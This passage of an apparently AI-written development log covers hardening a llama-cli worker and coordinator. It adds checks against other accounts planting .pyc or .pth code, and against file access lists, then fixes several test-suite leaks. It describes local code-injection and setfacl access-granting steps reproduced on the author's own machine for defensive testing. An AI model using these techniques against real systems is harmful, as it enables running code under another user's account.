**Honest limits:** this guards against *other accounts* on the rig, not root or anything running as you. The model is still opened by name after its hash, so you (or root) could swap it in that gap; re-checks and hidden tests are what catch that. A llama.cpp installed by a different account (for example a shared Homebrew owned by a `linuxbrew` user) is refused: use your own copy or a root-installed one. Nothing ran on a GPU.

**What you learned**
1. **A folder's permissions protect the files inside it.** Even if `llama-cli` itself is read-only, anyone who can write to its folder can rename it away and put a new file with the same name there. That's why the check walks every folder up to `/`.
2. **Running a program means trusting everyone who can change it.** The program runs with *your* rights, so its safety is only as good as the weakest folder on its path.
3. **"Check, then use" leaves a gap.** Checking a file's fingerprint and then opening it again by name gives someone a moment to swap it. You close the gap by making sure nobody else *can* swap it.
4. **The sticky bit is why `/tmp` is safe to share.** Everyone can create files there, but only the owner can delete or rename theirs. That one bit is the difference between "shared" and "anyone can replace your stuff".

## 2026-12-11 (UTC): the worker's own Python code can't be changed by other accounts (0.5.138)

**Why this, this hour.** The open PR (#5) has green CI and merges cleanly, and `main` has nothing the drafts branch lacks. Every unchecked task still needs the rig or a decision from you, so this is another "code audit" pass. The last two passes asked who else on the machine can change `.env` (0.5.136) and the llama-cli program and model file (0.5.137). The obvious next question: who else can change **the worker's own Python code**, the packages it imports, and the Python program that runs it?

**Found (on 0.5.137, real runs with two accounts: `rigowner` runs `demo_worker.py` from a venv, `nobody` is the stranger):**

```
(1) app/__pycache__ open to others  -> nobody wrote its own .pyc for app/screen.py; the next start ran it
                                       AS rigowner (uid 30033; it listed rigowner's home folder).
                                       app/screen.py itself: untouched, still read-only (sha256 unchanged)
(2) venv open to others ("shared")  -> nobody dropped a one-line zz_helper.pth into site-packages;
                                       Python ran it AS rigowner (uid 30033) at start
```

In plain words:
- **(1) is the sneaky one.** Python saves a compiled copy of each module in `__pycache__` and runs that copy whenever its header matches the source file's time and size. So reading `screen.py` tells you nothing if someone else can write to the cache folder: the code you can read isn't the code that runs.
- **(2)** `.pth` files in site-packages are meant to add folders to Python's search path, but a line starting with `import` gets *run* at every start. A venv made "shared" so others can `pip install` lets anyone add one. The same open folder also lets anyone replace a package, or certifi's list of trusted certificate authorities, which decides whom the worker's https connections trust.

**Shipped (`code-files-v1`)**
- New `app/code_files.py`, run once when the worker starts (right after `.env`, **before it reads its key or contacts anyone**) and when the coordinator starts (before it takes the ledger lock). It checks:
  - every folder Python loads code from (`sys.path`) and everything inside it: yours or root's, and nobody else can add or change files. **The sticky bit (like `/tmp`) doesn't excuse a code folder**, because adding a new file *is* the attack;
  - the folders above (same rule as last hour, sticky ones fine);
  - path entries that don't exist yet (Python lists some, like `python313.zip`) can't be created by others;
  - the Python program and the venv's `pyvenv.cfg`.
- The message tells you the fix: one `chmod -R go-w <folder>` line when lots of files are open, and files another account owns listed one by one ("if you didn't put it there, delete it").
- `python -m app.code_files` runs the same check on its own.

**Proof**
- Same runs after: the worker stopped with `Stopped: other users on this machine can change code the worker runs (code-files-v1)`, listing `chmod -R go-w /srv/rig/prototype` and `zz_helper.pth ... belongs to another user (uid 65534)`, before reading a key. After running the printed `chmod` and deleting the planted files, it started normally and went on to contact the coordinator.
- 32 tests in `tests/test_code_files.py`. **The 2 start-up tests fail on the old worker and coordinator**; the other 30 check the new rule itself. One of them uses the real `nobody` account when run as root.
- I broke the new code 21 ways on purpose (sticky allowed on code folders, files or file owners not checked, subfolders not walked, hidden folders walked, links not followed, missing entries skipped or sticky-excused, folders above skipped, `pyvenv.cfg`/program/archives skipped, planted files folded away, no size cap, control characters shown, group bits ignored, a failed check remembered as clean, a clean one not remembered, the worker or the coordinator not checking): **21 of 21 caught.**
- Lint (ruff): the new files are clean; the changed files show the same 3 old notes as before.
- It takes about 0.2 s at start on this machine, both for the rig's venv and for a system Python with about 46,000 code files on its path.
- **Full suite on the working tree: 4,002 passed, 2 skipped** (the same 2 skips as before), run in four parallel parts. Before this change: 3,970. The tests that read the docs were run again after the doc edits (538 passed, 2 skipped). After committing, the release check that needs a clean tree ran and passed too (`tests/test_release.py`, 54 of 54), so **on the committed tree: 4,003 passed, 1 skipped**.
- **Then CI failed, and that was a real finding.** On GitHub's test machine, the preinstalled Python (`/opt/hostedtoolcache/Python/3.11.18`, about 13,000 files) and the folders above it, up to `/opt`, can be written by other accounts on that machine. So the coordinator and the worker refused to start there, exactly as they should, and every test that starts one failed (the checkout and everything else passed). GitHub's machines are single-use, so the fix belongs in CI: a new step closes that Python with the same `chmod go-w` the check prints (with `sudo`, after installing packages), then runs `python -m app.code_files` by itself so the result shows by name in the CI log. The check itself didn't change.
- **The second and third CI runs taught one more thing.** The new step passed, but by the time the tests ran, 31 files under that Python were open again. My first guess was the runner's "umask" (the setting that decides who can write *new* files), so I set `umask 022`: the third run still showed the same 31, so that guess was wrong, or at least not the whole story. What stays true: Python writes fresh `.pyc` cache files while it imports, and on that machine new files under its Python come out writable by others whatever the umask (most likely the folder's own default permissions). So the tests now run with `PYTHONDONTWRITEBYTECODE=1` (Python writes no cache files), the close step sits right before them, and if the self-test ever fails again it lists every path instead of a count. I re-ran the whole suite here that way: 4,002 passed, 2 skipped.
- **CI is green after that** (both runs): the new step printed `OK (code-files-v1): no other account can change the code this Python runs`, and GitHub ran **3,999 passed, 5 skipped** (the extra skips are the tests that need root, which GitHub doesn't run as).

**Honest limits:** the check runs *after* Python has started, so code that was already planted has run once by then. It finds the open door and stops before keys and work, but it can't undo that run. Close the door, and if other people really had access, make new keys. It runs at start only, not before every job. The one-off operator tools don't check. It guards against other *accounts*, not root or anything running as you. Nothing ran on a GPU.

**What you learned**
1. **The code you can read isn't always the code that runs.** Python runs the cached `.pyc` in `__pycache__` if its header matches the source. Whoever can write the cache folder controls the program, even if the `.py` file is locked down.
2. **Some "config" files are really code.** A `.pth` file looks like a list of folders, but any line starting with `import` gets run. The same goes for `pyvenv.cfg`, which picks which Python a venv uses. Treat them like programs.
3. **The sticky bit protects existing files, not empty names.** In `/tmp` nobody can delete or rename your file, but anyone can *create* a new one. For a folder Python imports from, creating `json.py` is all an attacker needs. So the sticky-folder exception from last hour is right for folders *above* the code and wrong for the code folders themselves.
4. **A program can't fully check itself after it has started.** By the time the check runs, Python has already loaded some code. That's why the real fix is the `chmod` (prevention), and the check is how you find out (detection).
5. **Even professional setups have this.** GitHub's own preinstalled Python can be written by other accounts on its test machines. It's harmless there because each machine runs one job and is thrown away, but on a rig that stays up for months the same open folder would be a real way in.

## 2026-12-11 (UTC): access lists the permission bits don't show (0.5.139)

**Why this, this hour.** First, last hour's CI fix worked: the run on `69a4b0d` (tests with no `.pyc` files) passed, so PR #5 is green again and `main` has nothing the drafts branch lacks. Every unchecked task still needs the rig or a decision from you, so this is another "code audit" pass. The last three passes all ask one question: "can another account on this machine change (or read) this file?" They answer it from the nine `rwxrwxrwx` letters. Linux has a second way to hand out access, and I wanted to know if it slips past.

**Found (on 0.5.138, real runs with two accounts: `rigowner` with its own private group runs the rig, `nobody` is the stranger):**

```
setfacl -m u:nobody:rwx  on the llama-cli folder  -> nobody put a file next to llama-cli
setfacl -m u:nobody:rw   on tiny.gguf             -> nobody changed the model file
setfacl -m u:nobody:rw   on .env                  -> nobody appended OPERATOR_TOKEN=x
                                                     env-file-v1, run-files-v1, code-files-v1: "no problems" for all three
setfacl -d -m u:nobody:rwx on app/                -> the .pyc Python wrote there next could be changed by nobody,
                                                     even with umask 022
```

In plain words:
- An **access list** (ACL) is an extra list on a file: "also let *this* account read/write". `ls -l` shows it only as a `+` at the end of the letters (`-rw-rw-r--+`).
- Once a file has one, the middle three letters (the "group" letters) stop meaning the group. They become the list's **mask**: the most anyone named on the list can get. Our checks ignore the group letters when the group is just you, so a list naming a stranger looked harmless.
- A folder can also carry a **default list**: what every *new* file made inside gets. That beats the umask. It's the likely explanation for last hour's CI mystery (new files under GitHub's Python came out open "whatever the umask"); see the CI line under Proof.

**Shipped (`acl-v1`)**
- New `app/acl.py` reads the list straight from the file (`system.posix_acl_access`, and `system.posix_acl_default` for folders) and decodes it.
- The shared checks now read the list whenever the group letters could be hiding one, and count an entry for any account other than the owner, you or root (or a group with someone else in it). If the list can't be read, it counts as open.
- Code folders (`code-files-v1`) also may not have a default list that opens new files to others. The message says `setfacl -k <folder>`.
- CI's "close the runner's Python" step now counts the access lists under it, prints the number, removes them, then runs the usual `chmod`.

**Proof**
- Same runs after: all four refused with their usual messages. Then I ran exactly the printed fixes (`chmod go-w`, `chmod 600`, `setfacl -k`): `nobody` got "Permission denied" on all of them and every check came back clean.
- 27 tests in `tests/test_acl.py`. **The 6 end-to-end ones fail on the old code** (the others call the new helper directly). 2 of them use real `setfacl` on this disk.
- I broke the new code 20 ways on purpose (mask ignored, default "other" or "group" ignored, version, length or size not checked, read errors swallowed, stranger allowed, owner counted, named groups ignored, failing open, read check using write, list always read, default list never read, code files or folders skipping it, no folding, wrong path read): **20 of 20 caught.**
- Lint (ruff): clean on the new and changed files.
- Start-up time of the code check: about 0.2 s, the same as before within noise (it only reads a file's list when its group letters could hide one).
- **Full suite on the working tree: 4,029 passed, 2 skipped** (the same 2 skips as before), run in two parallel halves. Before this change: 4,002. Four timing tests in `test_child_stop.py` failed under that load and passed when re-run on their own (16 of 16), the same ones as the last two hours; I didn't touch that code.
- **CI is green** (both runs on `bf308d5`): GitHub ran **4,026 passed, 5 skipped**. The new step printed `files and folders under /opt/hostedtoolcache/Python/3.11.18/x64 with access lists (acl-v1): 3446`. So GitHub's own Python *does* carry access lists, which very likely explains why `umask 022` didn't help last hour. After removing them the check said `OK (code-files-v1)`.

**Honest limits:** Linux POSIX access lists only. Network drives with NFSv4 lists, macOS (`chmod +a`) and Windows keep their own kind and aren't read. Like the checks it fixes, this guards against *other accounts*, not root or anything running as you. Nothing ran on a GPU.

**What you learned**
1. **`ls -l` doesn't tell the whole story.** A `+` after the permission letters means there's an access list; `getfacl <file>` shows who's on it.
2. **With a list, the group letters change meaning.** They become the mask, the ceiling for everyone named on the list. That's why `chmod go-w` still fixes it: lowering the mask takes write away from every name on the list at once.
3. **A folder's default list beats your umask.** Your umask says "new files: not writable by others", but a default list on the folder wins. If files keep "coming back" open after you fixed them, check the folder with `getfacl`.
4. **When a check can't read something, it should assume the worst.** If the list can't be read, the code counts it as open. The fix it prints works either way, so failing closed costs you one `chmod`, not a break-in.

## 2026-12-11 — 0.5.140: CI fix, two coordinators starting at the same instant

**Why this, this hour.** PR #5's CI went red on `dd16614`: **1 failed, 4,025 passed**. Fixing a red PR comes before any new work. The failing test was `test_real_uvicorn_with_several_workers_refuses_to_start`: it starts a real `uvicorn --workers 2` and expects the second worker to refuse with "another coordinator is already running on this ledger (process ...". On GitHub the server did stop as it should ("Stopping parent process" is in the log), but the refusal said only "...on this ledger." with no process named.

**Root cause (found before fixing).** Taking the one-coordinator lock is two steps: (1) lock the file, (2) write a note `pid=1234 since=...` into it. Two uvicorn workers start at practically the same moment, so the loser can bump into the lock between steps 1 and 2. It then reads an empty file and can't say who holds it. Nothing was broken about the lock itself (the second coordinator still refused to start); only the message lost a detail. It passed here before because this machine is fast enough that the gap is usually missed.

**Reproduced.** A new test holds the lock in a child process *without* a note, writes the note 0.3 s later, and starts a second coordinator in between. On 0.5.139 it failed with exactly the message GitHub printed.

**Shipped.** When the loser finds no readable note, it re-reads the note every 0.05 s for up to 1 s (`_holder_soon` in `app/coordinator_lock.py`). The lock itself still never waits; only the message does. A second new test checks that a holder whose note is never readable is still refused quickly (under 3 s) with the plain message.

**Proof**
- The gap test fails on the old code, passes on the new.
- The real two-worker uvicorn test and the gap test, run 10 times in a row: 10 of 10 passed.
- All 15 tests in `tests/test_one_coordinator.py` pass.
- **Full suite: 4,029 passed, 4 skipped** (umask 022, no `.pyc` files, as CI runs it).
- Lint (ruff): clean on the changed files.

**Honest limits.** If an *old* note from a previous run is still in the file, a loser in that same gap could briefly name the old process. The lock is still correct; only the name in the message could be stale. Software only; nothing ran on a GPU.

**What you learned**
1. **A "race" is two things happening at nearly the same time where the order matters.** Here: "lock the file" and "write who I am" are two steps, and someone can look in between.
2. **A test that passes on your machine and fails in CI often means timing.** A slower or busier machine opens gaps a fast one usually closes. The fix is to handle the gap, not to re-run until it's green.
3. **Reproduce it on purpose first.** By making the gap 0.3 s long in a test, the bug fails every time instead of once in a while, so you can prove the fix works.
4. **Wait only where it's harmless.** The lock decision stays instant; we only wait (at most 1 s) to make the error message more useful.

## 2026-12-11 — 0.5.141: the stop-signal tests no longer depend on how they're started (`test-signals-v1`)

**Why this, this hour.** CI on 0.5.140 (`29d243a`) is green, so PR #5 has nothing to fix. Every unchecked task still needs the rig or a decision from you. But the last three build logs each said "four timing tests in `test_child_stop.py` failed under load and passed when re-run on their own". A test that fails now and then can turn your PR red for no real reason, so I went after the cause instead of re-running.

**Found: it wasn't load.** I ran the file under six busy CPU loops: 16 of 16 passed. Then I started it the way the earlier runs were started (unchanged 0.5.140 code):

```
pytest &   (background job in a script)  -> 1 failed: the Ctrl-C test
nohup pytest                              -> 3 failed: the hang-up (SIGHUP) tests
both, in two parallel background halves  -> the "4 failures" from earlier logs
```

In plain words: a program inherits "ignore this signal" from whoever started it. `nohup` hands down "ignore hang-up"; a script's background job (`cmd &`) hands down "ignore Ctrl-C". The worker deliberately leaves an ignored signal alone (that's how `nohup` keeps a worker alive after you close the terminal). So the tests were really checking how *pytest* had been started, not the worker.

**Shipped (tests only; the worker code is unchanged)**
- Every helper "worker" in the tests now starts with the signals a terminal gives (hang-up and `kill` at their defaults, Ctrl-C on). Tests that want something else (the `nohup` test) still say so.
- The two tests that run inside pytest itself reset those signals for their own run and put them back afterwards.
- One new test covers the real-life background case: a worker started with `&` from a script **ignores Ctrl-C** (left alone, as designed) but a plain `kill` still stops llama-cli, deletes the hidden test's prompt file and exits 143 with "Stopped (SIGTERM)".

**Proof**
- `tests/test_child_stop.py` started four ways (foreground, background, `nohup`, `nohup` in the background): **17 of 17 passed each time**.
- I broke things on purpose 7 ways (no terminal start under `nohup`, the same in the background, the in-process reset doing nothing, the background start not applied, the guard dropping SIGTERM, the guard switching an ignored Ctrl-C back on, the guard replacing ignored handlers): **7 of 7 caught**.
- Lint (ruff): clean.
- **Full suite: 4,030 passed, 4 skipped, 0 failed** (Python 3.13, umask 022, no `.pyc` files, 2 parallel workers), and I started it with `nohup` in the background on purpose, the kind of start that used to fail 4. Before: 4,029.

**Honest limits.** Only these signal tests were looked at; I didn't hunt for other tests that depend on the outside environment. Correction to earlier entries: the 4 failures they put down to "load" were this. Nothing ran on a GPU.

**What you learned**
1. **Signals are messages from the system to a program:** SIGTERM is a polite "please stop" (`kill`), SIGHUP is "your terminal went away", SIGINT is Ctrl-C, SIGKILL is "stop now" and can't be caught.
2. **A program inherits "ignore" from its parent.** That's how `nohup` works, and why `cmd &` in a script can't be stopped with Ctrl-C.
3. **A test should set up the world it checks, not borrow it.** These tests silently took the signals from whoever launched pytest; now they set them on purpose.
4. **Check the explanation before you write it down.** "It fails under load" sounded right but didn't reproduce; "it fails when started in the background" did, every time. Reproducing it is what tells the two apart.

## 2026-12-11 — 0.5.142: a test that leaves the process changed now fails by name (`test-leaks-v1`)

**Why this, this hour.** CI on 0.5.141 (`1ab2260`) is green, `main` hasn't moved, and every unchecked task still needs the rig or a decision from you. Last hour's "honest limits" said I hadn't looked for other tests that depend on the world around them. Then my own baseline run (4 in parallel) had **1 failure that CI never showed**, so I went looking.

**How tests can break each other.** pytest runs many tests in one Python process. Some tests change something process-wide on purpose: the umask (who may read new files), the environment, what Ctrl-C does. If one forgets to put it back, every later test in that process runs in a changed world. Which tests share a process changes from run to run, so the failure looks random and lands far from the cause.

**Shipped**
- **A guard (`tests/conftest.py`).** Before every test it takes a snapshot of the umask, working folder, environment, signal handlers, resource limits, socket timeout, `logging.disable`, `sys.path`, and a dozen library functions tests swap for fakes (`time.time`, `os.replace`, `socket.socket`...). Afterwards it compares. Anything left changed fails *that* test, naming what changed (variable names only, never values, so a leaked token can't land in a CI log), and puts it back so the next test starts clean.
- **Leak 1, umask 077 (`test_check_out.py`).** Its comment said "restored after the test", but `monkeypatch.setattr(os, "umask", os.umask)` restores the *function*, not the *value*. **Shown on 0.5.141:** `test_backup_restore.py` passes alone (33 passed), but run after `test_check_out.py` in one process: **1 failed** (`test_sqlites_own_backup_would_have_been_readable_by_everyone`). Fixed both ends: the leaking test now saves and restores the value, and the backup test sets the umask it checks instead of borrowing the caller's (it passes under umask 077 now too).
- **Leak 2, a misspelled setting (`test_settings_names.py`).** The fixture put back only the correctly spelled setting names, so the typo `BNH_COORDINATOR_KY` the test writes on purpose stayed in the environment. The fixture now puts back the whole environment.
- 7 new tests for the guard (`tests/test_test_leaks.py`), including one that runs a real leaking test in a separate pytest and checks it fails by name while the next test starts clean.

**Proof**
- Guard on, before the fixes: **6 errors** in `test_check_out.py` (one per tool), all "umask: was 0o22, left as 0o77"; the full suite then found the one in `test_settings_names.py`.
- Broke the guard on purpose 6 ways (no restore, umask not watched, compare always "same", pytest's own variable counted, values shown, a signal not watched): **6 of 6 caught**.
- Lint (ruff): clean on the new files.
- **Full suite, 2 in parallel: 4,037 passed, 4 skipped, 0 failed.** Before: 4,030.
- **Full suite in one process (the way CI runs it, umask 022, no `.pyc`): 4,038 passed, 3 skipped, 0 failed** (one skip differs from the parallel run because it depends on how the tests are split up).

**Honest limits.** The one failure from my first run (`test_guess_slots.py::test_after_the_burst_the_client_is_locked_out_even_with_the_real_token`) **did not come back** in 26 more tries (a second full parallel run, 12 runs under busy CPUs, 24 copies six at a time). I didn't see its message (I'd cut the output short), so I don't know the cause. The lock-out logic records each failure before the reply leaves, and neither leak found here touches it. One guess: its last request uses httpx's 5-second default timeout while the burst uses 30 s. I did **not** change it on a guess; if it shows up again, the error text will say. Not covered by the guard: threads or child processes a test leaves running, open files, and module-level variables inside `app/`. I didn't run the full suite under a different umask (077) to find other tests that borrow 022. Nothing ran on a GPU.

**What you learned**
1. **"Restored" has to mean the value, not the tool.** Putting back `os.umask` (the function) did nothing; putting back `0o022` (the setting) is what counts. A comment saying "restored" isn't proof. A check that compares before and after is.
2. **A test can fail because of a different test.** If a test passes alone but fails in the full run, look at what ran *before* it in the same process.
3. **Make the computer catch the whole class, not just this bug.** Fixing two leaks helps today. The guard catches the next one the moment someone writes it, and names the guilty test.
4. **Don't fix what you can't reproduce.** One failure stayed unexplained. Writing down what was ruled out is better than a "fix" that might hide it.

## 2026-12-11 — 0.5.143: the test suite no longer runs out of open files (`test-open-files-v1`)

**Why this, this hour.** CI on 0.5.142 (`a558743`) is green, `main` hasn't moved, and every unchecked task still needs the rig or a decision from you. Last hour's "honest limits" listed two things the new guard didn't cover: open files, and the suite under a stricter umask. I ran both.

**Found 1: tests that borrow the outside world (small).**
- Full suite under umask 077: **1 failed**, the guard's own umask test. It changed the umask *to* 077 and expected a change, but under 077 that's no change at all. It now picks a value different from the current one.
- Full suite under umask 002 (Ubuntu's usual setting for a normal user): **1 failed**, `test_a_lock_file_others_can_change_or_a_pipe_is_refused`. It counted *every* file the process had open (expected 1,069, got 1,065). That's what led to the big one.

**Found 2: the suite piles up open files (big).** 1,069 open files in one test process is far too many. A counter on every test showed about 3,000 left open across the run, a few per test, peaking at **1,670 in one process**. Almost all were ledger files: the database, its `-wal`/`-shm` side files and the lock file.

**Root cause (traced, not guessed).** The ledger closes its files when Python frees it, but these were never freed. Following the references from a dropped test coordinator back to something permanent led to FastAPI itself: `fastapi.dependencies.models` keeps a module-level cache (up to 4,096 entries) keyed by each route function. Our route functions hold the ledger, so the last few hundred test coordinators all stay alive, files open. A real coordinator builds one app per process, so **this only ever affected the tests**, not a running coordinator or worker.

**Why it matters to you.** A stock Ubuntu terminal lets one program have **1,024** files open (`ulimit -n`). GitHub's runner allows far more, so CI never saw it. **Shown on 0.5.142:** the full suite in one process under `ulimit -n 1024`: failures start at 12%, **2,963 failed or errored, 1,073 passed**, then pytest itself crashed with "Too many open files". So anyone running the full test suite on a stock Ubuntu machine (your rig included) would most likely have seen it fail for a reason that has nothing to do with the code being tested.

**Shipped (tests only; no change to `app/`)**
- `tests/conftest.py`: every `Ledger` opened during a test is noted, and closed once the test and all its fixtures finish. `Ledger.close()` is documented as safe: the ledger keeps working, it just lets go of its files.
- `tests/test_open_files.py`, 4 new tests, including one that runs **60 coordinators in a separate pytest under a 160-file limit**: it fails with "Too many open files" without the fix.
- The two "a refusal closes its file" checks in `test_one_coordinator.py` now count only the files in the test's own folder, so garbage collection closing some other test's file can't move the number. My own first version of the new test made the same mistake and failed once in the full run; fixed the same way.
- The umask test fix above.

**Proof**
- Open files left after `test_ledger_pages.py` + `test_browser_guard.py`: **~460 before, 12 after** (and those two files run 5 s faster).
- Broke it on purpose 3 ways (fixture doesn't close, close step skipped, a refusal leaving its lock file open): **3 of 3 caught**.
- `test_one_coordinator.py` under umask 022, 002 and 077: 15 of 15 each. The guard tests under 022, 077, 002 and 027: 7 of 7 each.
- Lint (ruff): clean on the changed files.
- **Full suite, one process like CI, under `ulimit -n 1024`: 4,041 passed, 4 skipped, 0 failed.** Before: 2,963 failures and a crash in the same conditions.

**Honest limits.** I didn't rerun the *whole* suite under umask 002 and 077 after the fixes (only the files that failed there). FastAPI's cache still keeps old test coordinators in *memory*; only their files are let go. Child processes or threads a test leaves running are still not checked. Nothing ran on a GPU.

**What you learned**
1. **Every open file uses a "file descriptor", and each program gets a limited number.** `ulimit -n` shows yours (usually 1,024 on Ubuntu). Run out and opening anything fails, even pytest writing its own report.
2. **"It closes itself when it's freed" only works if it's actually freed.** One cache somewhere still pointing at an object keeps it, and its files, alive forever. Closing things on purpose beats waiting for cleanup.
3. **CI's machine isn't your machine.** GitHub's runner allows thousands of open files, so this never showed there. Testing under your real limits (`ulimit -n 1024`, umask 002) is what found it.
4. **Measure only what your test is about.** Counting every open file in the process failed because of other tests; counting the files in the test's own folder checks exactly the thing in question.

## 2026-12-11 — 0.5.144: a test that leaves a program or thread running now fails by name (`test-leftovers-v1`)

**Why this, this hour.** CI on 0.5.143 (`f73b9c7`) is green, `main` hasn't moved, and every unchecked task still needs the rig or a decision from you. Last hour's "honest limits" left two checks open: programs or threads a test leaves running, and the whole suite under the stricter umasks. I did both.

**Measured first.** A small counter after every test of the full suite (4 in parallel) recorded anything the test had started that was still running. Result: **nothing that matters.** 4 AnyIO worker threads (Starlette's TestClient keeps them in a pool and they exit on their own after a few idle seconds) and 1 multiprocessing "resource tracker" (a helper Python starts once per process). So today's suite is clean; what was missing was a fence to keep it that way.

**Shipped (tests only; no change to `app/`)**
- **A guard (`tests/conftest.py`).** After every test it looks for child processes and threads the test started. It gives them **2 seconds** to finish on their own, then fails the test with their names. A leftover program is stopped (SIGTERM, then SIGKILL if it ignores that) and the message says which it took. A thread can't be stopped from outside in Python, so it's only named.
- **Nothing secret in the message.** A program is shown by file name and pid only, never its arguments (a prompt or a token can be in there), the same rule as the environment check.
- **Shared helpers are allowed:** AnyIO's idle worker threads and multiprocessing's resource tracker / fork server.
- Programs that already exited but weren't collected yet ("zombies") don't count as running.
- **A flake in my own new test, found and fixed before pushing.** One run of the new tests failed once; I'd cut the output short (the same mistake as two hours ago), so I reran them 15 times with two CPU-burning programs alongside: **8 of 15 failed**, all the same line. `Popen` can hand back a new program a few milliseconds before the kernel has finished swapping it in, and in that gap its name reads as empty. The test now waits for the name, and the guard falls back to the kernel's short name (`/proc/<pid>/comm`, no arguments either). After the fix: **15 of 15 passed** under the same load.
- 8 new tests (`tests/test_leftovers.py`), including one that runs real leaking tests in a separate pytest and checks the program is gone before the next test starts.

**Proof**
- Broke the guard on purpose 7 ways (no failure raised, zombies counted, no grace period, shared threads counted, no SIGKILL step, full command line shown, leftover not stopped): **7 of 7 caught**.
- Lint (ruff): clean on the changed files.
- **Full suite, 4 in parallel, umask 022: 4,041 passed, 4 skipped, 0 failed** with the guard on (before the new tests were added), and 5 m 15 s versus 5 m 45 s for the same run without it, so the check costs nothing you'd notice.
- **Final full suite after the flake fix, 2 in parallel, umask 022: 4,049 passed, 4 skipped, 0 failed.** Before: 4,041.
- **Full suite, 3 in parallel, umask 077: 4,049 passed, 4 skipped, 0 failed.**
- **Full suite in one process like CI, umask 002, `ulimit -n 1024`: 4,049 passed, 4 skipped, 0 failed** (14 min; both runs at the same time on a 2-core machine, so also a check under a busy CPU). That closes last hour's open check.

**Honest limits.** Only *direct* children are seen: a program started by a program the test started (a grandchild) isn't. Threads are only named, not stopped. The check reads Linux's `/proc`; on a Mac it's skipped. One warning remains in every run: `test_code_files.py` calls `fork()` while another thread exists (most likely one of the allowed AnyIO idle threads); it passes, and I didn't chase it. Nothing ran on a GPU.

**What you learned**
1. **A "child process" is a program your program started.** If nobody stops it, it keeps running after the test that started it is long gone, holding files, ports, or on the rig a GPU.
2. **A finished child is a "zombie" until its parent collects it.** It's not running; it's just waiting for someone to read how it ended. That's why the guard ignores zombies.
3. **SIGTERM asks, SIGKILL makes.** A program can ignore SIGTERM (a polite "please stop"); it can't ignore SIGKILL. Stopping things properly means asking first, then insisting.
4. **Measure before you build.** The measurement showed today's suite is clean, so this is a fence, not a fix, and the docs say so.
5. **A test that fails 1 time in 27 at rest can fail 8 times in 15 under load.** Making the computer busy on purpose turns a "random" failure into one you can see and fix.

## 2026-12-11 — 0.5.145: the leftover guard sees grandchildren and orphans; no more bare `fork()` (`test-leftovers-v2`, `test-fork-v1`)

**Why this, this hour.** CI on 0.5.144 (`6e890d9`) is green (test, vulns, Netlify checks), PR #5 has no conflicts, `main` hasn't moved, and every unchecked task still needs the rig or a decision from you. Last hour's "honest limits" left two things open: the guard only saw *direct* children, and one `fork()` warning in every run. Both point at the thing this project cares about most: a llama-cli left running on a card.

**Measured first.** I ran the whole suite with the test process set as a Linux "child subreaper" and a recorder after every test listing every new process below it, at any depth. Result: **all 4,049 passed with the setting on, and no test leaves a grandchild running.** 7 tests create orphans on purpose (they `kill -9` a worker and check its llama-cli dies too); all of those orphans had already ended. So, like last hour, this is a fence, not a fix.

**Shipped (tests only; no change to `app/`)**
- **Grandchildren (`tests/conftest.py`).** The guard now walks every process below the test, not just its direct children. Each leftover is named with the program that started it, e.g. `program 'sleep' (pid 12, started by 'sh' pid 11)`, and leftovers are stopped deepest first.
- **Orphans.** When a worker ends but the llama-cli it started keeps going, Linux normally hands that llama-cli to process 1 (init), where no test can see it. The test process now registers as a *child subreaper* (`prctl(PR_SET_CHILD_SUBREAPER)`), so such orphans are handed to it instead and caught like any other leftover. The programs tests start don't inherit the setting (checked), so the worker and coordinator behave exactly as on a rig.
- **No zombie pile-up.** Orphans that finish on their own are collected. A child that a `subprocess.Popen` or `multiprocessing` object still owns is left alone: collecting it would steal its exit code (Popen would then say 0). A test proves the real exit code (3) still arrives.
- **`stop_program` on a grandchild** now reads "stopped" from `/proc` rather than trusting `waitpid` (only its own parent can collect it); a grandchild that ignores SIGTERM is reported as "ignored SIGTERM, stopped by SIGKILL", not falsely as stopped.
- **The `fork()` warning is gone (`test-fork-v1`).** The `nobody` test in `test_code_files.py` used a bare `os.fork()` and then ran Python in the copy. It now switches account through `subprocess` (`user=65534`, `/bin/sh` writes the file), where fork and exec happen in C. A new check fails any `os.fork`, `os.forkpty`, `pty.fork` or multiprocessing "fork" context under `app/`, `tests/` or `demo_worker.py`; shown failing on the old file (`test_code_files.py:393 os.fork`).
- **A dead end, noted.** I first tried turning that warning into an error in `pyproject.toml`. It made things *worse*: CPython raises it from inside `os.fork()` where it can't propagate, so it was swallowed and the test passed with no warning at all. Reverted; the source check above replaces it.
- 9 new tests in `tests/test_leftovers.py`, including an end-to-end run of a separate pytest where one test leaves a worker and its llama-cli both running and another leaves only the orphaned llama-cli: both fail by name, everything is stopped before the next test, a finished orphan is collected, and the secret-looking argument never reaches the output.

**Proof**
- Broke the guard on purpose 9 ways (setting off, direct children only, parent not named, wrong stop order, grandchild "stopped" trusted from `waitpid`, orphans never collected, owned children collected too, zombies counted as running, the old direct-only list used): **9 of 9 caught**.
- Lint (ruff): clean on the changed files.
- **Full suite, 2 in parallel: 4,058 passed, 4 skipped, 0 failed**, and the fork warning no longer appears (only Starlette's httpx notice). Before: 4,049.
- **Full suite in one process like CI, umask 002, `ulimit -n 1024`: 4,058 passed, 4 skipped, 0 failed** (10 m 33 s; one warning, Starlette's httpx notice).

**Honest limits.** The orphan check is Linux only (3.4+); on a Mac orphans still go unseen (a test fails on Linux if the setting is missing, so it can't quietly switch off there). A program that starts its own subreaper or moves into another PID namespace (a container) would hide its children; nothing here does. The fork check reads the code, so a fork hidden behind another name (`from os import fork as f`) isn't caught. CI runs Python 3.11, which never printed the warning, so the code check is what holds the line there. Nothing ran on a GPU.

**What you learned**
1. **When a parent program dies, its children don't.** Linux "re-parents" them, normally to process 1. That's exactly how a llama-cli can keep a card busy after its worker is gone.
2. **A "subreaper" is a program that volunteers to adopt those orphans** for everything started below it. Docker's init and systemd do the same; here the test process does it so it can see them.
3. **Collect only what's yours to collect.** Reaping a finished child that a `Popen` object is still waiting for would make it report "exit code 0" even if the program failed. The guard checks who owns each child first.
4. **`fork()` + threads = possible hang.** Forking copies one thread but all the locks; if another thread held one, the copy waits forever. Start programs with `subprocess`, which does the risky part in C.
5. **A fix that makes a warning disappear isn't always a fix.** My first try silenced the warning instead of failing on it. Checking that the alarm actually rings (the old code must fail) is what caught that.

## 2026-12-11 — 0.5.146: a stop the moment the GPU program starts is handled properly (`stop-gap-v1`, `test-overlap-v1`)

**Why this, this hour.** CI on 0.5.145 (`394f02f`) is green (test, vulns, Netlify checks), PR #5 has no conflicts, `main` hasn't moved, and every unchecked task still needs the rig or a decision from you. Last session left one unexplained failure from a *parallel* run, so I ran the suite in a way nobody had yet: **4 test processes on this 2-core machine**. It failed 2 tests, neither the one I was looking for.

